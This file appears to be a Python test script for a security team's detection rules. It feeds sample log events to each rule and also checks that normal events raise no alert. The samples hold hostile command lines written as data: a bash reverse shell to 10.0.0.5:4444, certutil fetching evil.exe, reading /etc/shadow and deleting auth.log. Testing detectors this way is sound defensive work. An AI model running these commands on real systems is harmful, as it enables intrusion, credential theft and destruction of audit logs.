# Drishti SOC - check that every Sigma-style rule fires on a sample event
# Owner: Yash (SOC Core Lead)
#
#   python tools/test_rules.py
# Every line should say PASS. When you write a new rule, add a sample event here.
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from detection import rule_engine  # noqa: E402

SAMPLES = [
    ("DS-001", {"os": "linux", "event_type": "user_created", "user": "backdoor"}),
    ("DS-002", {"os": "windows", "event_type": "user_created", "user": "drishti_test"}),
    ("DS-003", {"os": "linux", "event_type": "user_added_to_admin", "user": "backdoor"}),
    ("DS-004", {"os": "windows", "event_type": "log_cleared", "user": "student"}),
    ("DS-005", {"event_type": "process_start", "process": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "command_line": "powershell.exe -NoProfile -EncodedCommand VwByAGkA"}),
    ("DS-006", {"event_type": "process_start", "process": "C:\\Windows\\System32\\whoami.exe", "command_line": "whoami /all"}),
    ("DS-007", {"event_type": "process_start", "process": "C:\\Windows\\System32\\net.exe",
                "command_line": "net localgroup Administrators"}),
    ("DS-008", {"event_type": "sudo_command", "command_line": "/usr/bin/cat /etc/shadow"}),
    ("DS-009", {"event_type": "sudo_command", "command_line": "/usr/bin/rm -rf /var/log/auth.log"}),
    ("DS-010", {"event_type": "process_start", "process": "C:\\Windows\\System32\\certutil.exe",
                "command_line": "certutil -urlcache -f http://x/evil.exe evil.exe"}),
    ("DS-011", {"event_type": "process_start", "process": "C:\\Windows\\System32\\schtasks.exe",
                "command_line": "schtasks /create /tn Test /tr cmd.exe /sc once /st 23:59"}),
    ("DS-012", {"os": "linux", "event_type": "login_success", "user": "root"}),
    ("DS-013", {"event_type": "sudo_command", "command_line": "/usr/bin/bash -c bash -i >& /dev/tcp/10.0.0.5/4444 0>&1"}),
    ("DS-014", {"event_type": "network_connection", "dst_ip": "192.168.43.50", "dst_port": "4444"}),
]

# Normal events that must NOT match any rule (checks for false alarms)
NORMAL = [
    {"os": "linux", "event_type": "login_success", "user": "student"},
    {"event_type": "process_start", "process": "C:\\Windows\\notepad.exe", "command_line": "notepad.exe"},
    {"event_type": "process_start", "process": "C:\\Windows\\System32\\net.exe",
     "command_line": "net user drishti_test P@ss /add"},
    {"event_type": "sudo_command", "command_line": "/usr/bin/apt update"},
]

rules = {r["id"]: r for r in rule_engine.load_rules()}
print(f"Loaded {len(rules)} rules\n")
failed = 0
for rule_id, event in SAMPLES:
    ok = rule_engine.matches(event, rules[rule_id])
    failed += not ok
    print(f"{'PASS' if ok else 'FAIL'}  {rule_id}  {rules[rule_id]['title']}")
for event in NORMAL:
    hits = [rid for rid, r in rules.items() if rule_engine.matches(event, r)]
    failed += bool(hits)
    print(f"{'PASS' if not hits else 'FAIL'}  normal event, no alert expected  {hits or ''}")
print("\nAll tests passed!" if not failed else f"\n{failed} test(s) failed")
